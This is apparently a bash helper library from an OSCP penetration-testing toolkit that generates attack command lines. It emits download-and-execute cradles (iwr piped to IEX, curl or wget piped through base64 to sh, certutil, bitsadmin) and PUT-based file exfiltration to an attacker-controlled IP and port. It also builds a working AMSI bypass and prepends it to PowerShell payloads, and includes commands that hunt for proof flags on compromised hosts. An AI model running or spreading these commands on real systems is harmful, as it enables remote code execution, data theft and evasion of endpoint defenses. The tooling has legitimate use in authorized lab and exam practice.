#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
# shellcheck source=~/oscp/scripts/common/encoding_utils.sh
source $SCRIPTDIR/encoding_utils.sh

remove_color_to_log() {
    cat | sed -u -E 's/\x1b\[[0-9;]*[mKXCJ]//g' | sed -u -E 's/\x1b\]0;.*\x07//g' | sed -u -E 's/\x1b\[0m//g' | sed -u -E 's/\x1b\[\?[0-9]+[hl]//g' | sed -u -E 's/\x1b\[C\x1b\[C\x1b\[C.*//g' | sed -u -E ':a;s/[^\x08]\x08//g;ta' | sed -u -E 's/\x07//g' | sed -u -E 's/\x1b\[H//g' | sed -u -E 's/\x1b\[[0-9]+;[0-9]+H//g' #| sed -u 's/\x1b\[[0-9]*
}

escape_sed() {
    local input="$1"
    # Escape special characters for sed
    echo "$input" | sed -E 's/([\/&])/\\\1/g' | sed -E 's/\*/\\*/g' | sed -E 's/\(/\\\(/g' | sed -E 's/\)/\\\)/g' | sed -E 's/\|/\\\|/g' | sed -E 's/\[/\\\[/g' | sed -E 's/\]/\\\]/g' | sed -E 's/\$/\\\$/g' | sed -E 's/\^/\\\^/g' | sed -E 's/\+/\\\+/g' | sed -E 's/\./\\\./g' | sed -E 's/\?/\\\?/g' | sed -E 's/\{/\\\{/g' | sed -E 's/\}/\\\}/g' | sed -z 's/\n$//' | sed -z 's/\n/\\n/g'
}

escape_double_quotes() {
    local input="$1"
    # Escape double quotes for use in strings
    echo "$input" | sed -E 's/([^\\])"/\1\\"/g'
}

escape_sql_quotes() {
    local input="$1"
    # Escape single quotes for use in SQL strings
    # If already escaped, do not escape again
    echo "$input" | sed -E "s/'/''/g"
}

remove_trailing_backslash() {
    local input="$1"
    echo "${input%\\}"
}

trim() {
    local var="$*"
    var="${var#"${var%%[![:space:]]*}"}"
    var="${var%"${var##*[![:space:]]}"}"
    printf '%s' "$var"
}

prepare_windows_temp_dir() {
    set_windows_temp_dir
}

get_windows_temp_dir() {
    set_windows_temp_dir
}

create_windows_temp_dir() {
    set_windows_temp_dir
}

set_windows_temp_dir() {
    if [[ -z $temp_dir ]]; then
        temp_dir="C:\\Windows\\Tasks"
    fi
    if [[ ! -z $temp_dir ]]; then
        temp_dir="${temp_dir%\\}"
    fi
}

prepend_temp_dir() {
    local file=$1
    if [[ ! -z $temp_dir ]]; then
        if [[ $file == *"$temp_dir"* ]] || [[ $file == *":\\"* ]]; then
            echo "$file"
            return 0
        fi
        file="$temp_dir\\$file"
    fi
    echo "$file"
}

generate_windows_download() {
    if [[ ! -z "$windows_download_type" ]]; then
        if [[ "$windows_download_type" == "powershell" ]]; then
            generate_iwr "$1" "$2"
        elif [[ "$windows_download_type" == "certutil" ]]; then
            generate_certutil "$1" "$2"
        elif [[ "$windows_download_type" == "bitsadmin" ]]; then
            generate_bitsadmin "$1" "$2"
        elif [[ "$windows_download_type" == "cradle" ]]; then
            generate_iwr_cradle "$1"
        else
            echo "Unsupported shell type: $windows_download_type"
        fi
    else
        generate_iwr "$1" "$2"
    fi
}

generate_certutil() {
    local file=$1
    local outfile=$2
    if [[ -z $outfile ]]; then
        outfile=$file
    fi
    file=$(prepend_temp_dir "$file")
    if [ -z "$http_ip" ] || [ -z "$http_port" ]; then
        echo "HTTP IP address and port must be set before running certutil."
        return 1
    fi
    echo "certutil -urlcache -f http://$http_ip:$http_port/$file $outfile;"
}

generate_bitsadmin() {
    local file=$1
    local outfile=$2
    if [[ -z $outfile ]]; then
        outfile="$file"
    fi
    outfile=$(prepend_temp_dir "$outfile")
    if [ -z "$http_ip" ] || [ -z "$http_port" ]; then
        echo "HTTP IP address and port must be set before running bitsadmin."
        return 1
    fi    
    echo "bitsadmin /Transfer myJob http://$http_ip:$http_port/$file $outfile;"
}

generate_iwr() { 
    local file=$1
    local outfile=$2
    if [[ -z $outfile ]]; then
        outfile=$file
    fi
    outfile=$(prepend_temp_dir "$outfile")
    if [ -z "$http_ip" ] || [ -z "$http_port" ]; then
        echo "HTTP IP address and port must be set before running iwr."
        return 1
    fi
    if [[ ! -z $force_download ]] && [[ "$force_download" == "true" ]]; then
        echo "iwr -uri http://$http_ip:$http_port/$file -OutFile $outfile;"
        return 0
    fi
    echo "if (-not (Test-Path $outfile)) { iwr -uri http://$http_ip:$http_port/$file -OutFile $outfile -UseBasicParsing; };"
}

generate_iwr_cradle() {
    local file=$1
    if [ -z "$http_ip" ] || [ -z "$http_port" ]; then
        echo "HTTP IP address and port must be set before running iwr."
        return 1
    fi
    echo "iwr -Uri http://$http_ip:$http_port/$file  -UseBasicParsing | IEX;"
}

upload_file() {
    local file=$1
    local infile=$2
    if [[ -z $infile ]]; then
        infile=$file
    fi
    infile=$(prepend_temp_dir "$infile")
    if [ -z "$file" ]; then
        echo "File must be specified for upload."
        return 1
    fi
    if [[ $windows_download_type == "bitsadmin" ]]; then
        echo "bitsadmin /create /upload MyWebDAVUpload;"
        echo "bitsadmin /addfile MyWebDAVUpload http://$http_ip:$http_port/$file $infile;"
        echo "bitsadmin /resume MyWebDAVUpload;"
        echo "bitsadmin /complete MyWebDAVUpload;"
    else
        echo "iwr -Uri http://$http_ip:$http_port/$file -InFile \"$infile\" -Method Put -UseBasicParsing ;"
    fi
}

upload_file_windows() {
    upload_file "$1" "$2"
}

upload_file_linux() {
    local file=$1
    local infile=$2
    if [[ -z $infile ]]; then
        infile=$file
    fi
    if [ -z "$file" ]; then
        echo "File must be specified for upload."
        return 1
    fi
    if [ -z "$http_ip" ] || [ -z "$http_port" ]; then
        echo "HTTP IP or port is not set."
        return 1
    fi
    if [[ -z "$upload_method" ]]; then
        upload_method="wget,curl"
    fi   
    if [[ "$upload_method" == *"wget"* ]]; then
        echo "wget --method=PUT --body-file=$infile http://$http_ip:$http_port/$file"
    fi
    if [[ "$upload_method" == *"curl"* ]]; then
        echo "curl -X PUT --upload-file $infile http://$http_ip:$http_port/$file"
    fi
}

upload_file_python() {
    local file=$1
    local infile=$2
    if [[ -z $infile ]]; then
        infile=$file
    fi
    if [ -z "$file" ]; then
        echo "File must be specified for upload."
        return 1
    fi
    if [ -z "$http_ip" ] || [ -z "$http_port" ]; then
        echo "HTTP IP or port is not set."
        return 1
    fi
    echo "python3 -c \"import requests; f=open('$infile','rb'); r=requests.put('http://$http_ip:$http_port/$file',data=f); f.close(); print('Upload status:',r.status_code)\""
}

generate_download_linux() {
    generate_linux_download "$1" "$2"
}

set_linux_temp_dir() {
    if [ -z "$linux_temp_dir" ]; then
        linux_temp_dir="/tmp"
    fi
}

generate_linux_download() {
    local input_file="$1"
    if [ -z "$input_file" ]; then
        echo "File name is required."
        return 1
    fi
    if [ ! -f "$input_file" ]; then
        echo "File $input_file does not exist."
        return 1
    fi
    input_file=$(echo "$input_file" | sed -E 's/ /%20/g')
    local output_file=""
    if [ ! -z "$2" ]; then
        output_file="$2"
    else
        output_file="$input_file"
    fi
    if [[ ! -z "$linux_temp_dir" ]]; then
        output_file="$linux_temp_dir/$output_file"
    fi
    if [ -z "$http_ip" ] || [ -z "$http_port" ]; then
        echo "HTTP IP or port is not set."
        return 1
    fi
    if [[ $input_file == *.b64 ]]; then
        echo "curl http://$http_ip:$http_port/$input_file | base64 -d | sh"
        echo "wget http://$http_ip:$http_port/$input_file -qO- | base64 -d | sh"
        return 0
    fi
    local output_option=""
    output_option="-O \"$output_file\""  
    if [[ -z $download_method ]]; then
        download_method="wget,curl"
    fi
    if [[ $download_method == *"wget"* ]]; then
        echo "wget http://$http_ip:$http_port/$input_file $output_option"
    fi
    if [[ $download_method == *"curl"* ]]; then
        echo "curl http://$http_ip:$http_port/$input_file -o \"$output_file\""
    fi

}

powershell_check_scheduled_task() {
    local scheduled_taskname=$1
    if [[ -z $scheduled_taskname ]]; then
        echo "Task name is required."
        return 1
    fi
    echo "\$task = get-scheduledtask $scheduled_taskname"
    echo '$task.Principal'
    echo '$task.Actions'
    echo '$task.Triggers.Repetition'

}
powershell_check_command_running() {
    local proccess_name=$1
    local arguments=$2
    if [[ -z "$proccess_name" ]]; then
        echo "Process name is required."
        return 1
    fi
    if [[ -z "$arguments" ]]; then
        echo "Arguments are required."
        return 1
    fi
    echo "\$runningScripts = Get-Process -Name $process_name | Where-Object { \$_.CommandLine -like \"*${arguments}*\" };"

}
remove_return() {
    local string=$1
    echo "$string" | tr -d '\r\n'
}

minimize_script() {
    local script=$1
    echo "$script" | tr '\n' ' ' | sed -E 's/[[:space:]][[:space:]]+/\ /g'
}

find_flag_windows() { 
    echo 'hostname;whoami;'
    echo 'foreach ($file in (Get-ChildItem -Path C:\ -Recurse -File -Include "local.txt","proof.txt" -ErrorAction SilentlyContinue)) { Write-Host "=== $($file.FullName) ==="; Get-Content $file.FullName -ErrorAction SilentlyContinue };'
    echo "ipconfig;"
}

find_flag_linux(){
    echo 'hostname;id;'
    echo 'find / \( -name local.txt -o -name proof.txt \) -type f -exec cat {} \; 2>/dev/null;'
    echo "ip addr;"
}

find_flag_linux_exam() {
    echo 'hostname;id;'
    echo 'find / \( -name local.txt -o -name proof.txt \) -type f -exec echo cat {} \; 2>/dev/null;'
    echo "ip addr;"
}

find_flag_windows_cmd() {
    echo 'hostname;whoami;'
    echo 'for /f %i in ('"'"'dir /s /b c:\*local.txt c:\*proof.txt 2^>nul'"'"') do @echo === %i === & @type "%i";'
    echo "ipconfig;"
}

count_hex() {
    local file="${1}"
    if [[ -z $file ]]; then
        echo "Usage: count_hex <file>"
        return 1
    fi
    if [[ ! -f $file ]]; then
        echo "File $file does not exist"
        return 1
    fi
    local count=$(grep -o '\\x[0-9a-fA-F][0-9a-fA-F]' "$file" | wc -l)
    echo "$count"
}

generate_random_string() {
    local length=${1:-16}
    tr -dc 'a-zA-Z0-9' < /dev/urandom | head -c "$length"
}

download_git_masterzip() {
    download_git_genericzip "$1" "$2" "master.zip"
}

download_git_mainzip() {
    download_git_genericzip "$1" "$2" "main.zip"
}

download_git_developmentzip() {
    download_git_genericzip "$1" "$2" "development.zip"
}
download_git_genericzip() {
    local url=$1
    local dir_name=$2
    local zip_name=$3
    if [[ -z $zip_name ]]; then
        zip_name="$(basename "$url")"
    fi
    if [[ ! -d "$dir_name" ]]; then
        wget -q -O "$zip_name" $url
        unzip -q "$zip_name"
        mv "$dir_name-$(basename "$zip_name" .zip)" "$dir_name"
        rm "$zip_name"
    fi    
}

is_base64_string() {
    local string=$1
    if [[ -z $string ]]; then
        echo "Usage: is_base64_string <string>"
        return 1
    fi
    if [[ $string =~ ^([A-Za-z0-9+/]{4})*([A-Za-z0-9+/]{2}==|[A-Za-z0-9+/]{3}=)?$ ]]; then
        return 0
    else
        return 1
    fi
}

convert_to_cradle() {
    local script=$1
    if [[ -z $script ]]; then
        echo "Usage: convert_to_cradle <script>"
        return 1
    fi
    local output_file="cradle_$(get_random).txt"
    if [[ ! -z $target_cradle_file ]]; then
        output_file="$target_cradle_file"
    fi
    local amsi_bypass=$(get_amsi_bypass)
    echo -n "$amsi_bypass" > "$output_file"
    echo -n "$script" >> "$output_file"
    output_cmd=$(generate_iwr_cradle "$output_file")
    echo "$output_cmd"
}

get_amsi_bypass() {
    echo "\$a=[Ref].Assembly.GetTypes();Foreach(\$b in \$a) {if (\$b.Name -like \"*iUtils\") {\$c=\$b}};\$d=\$c.GetFields('NonPublic,Static');Foreach(\$e in \$d) {if (\$e.Name -like \"*Context\") {\$f=\$e}};\$g=\$f.GetValue(\$null);[IntPtr]\$ptr=\$g;[Int32[]]\$buf = @(0);[System.Runtime.InteropServices.Marshal]::Copy(\$buf, 0, \$ptr, 1)" > bypass.txt
    generate_iwr_cradle bypass.txt

}

get_random() {
    if [[ ! -f random.txt ]]; then
        echo $RANDOM > random.txt
    fi
    cat random.txt
}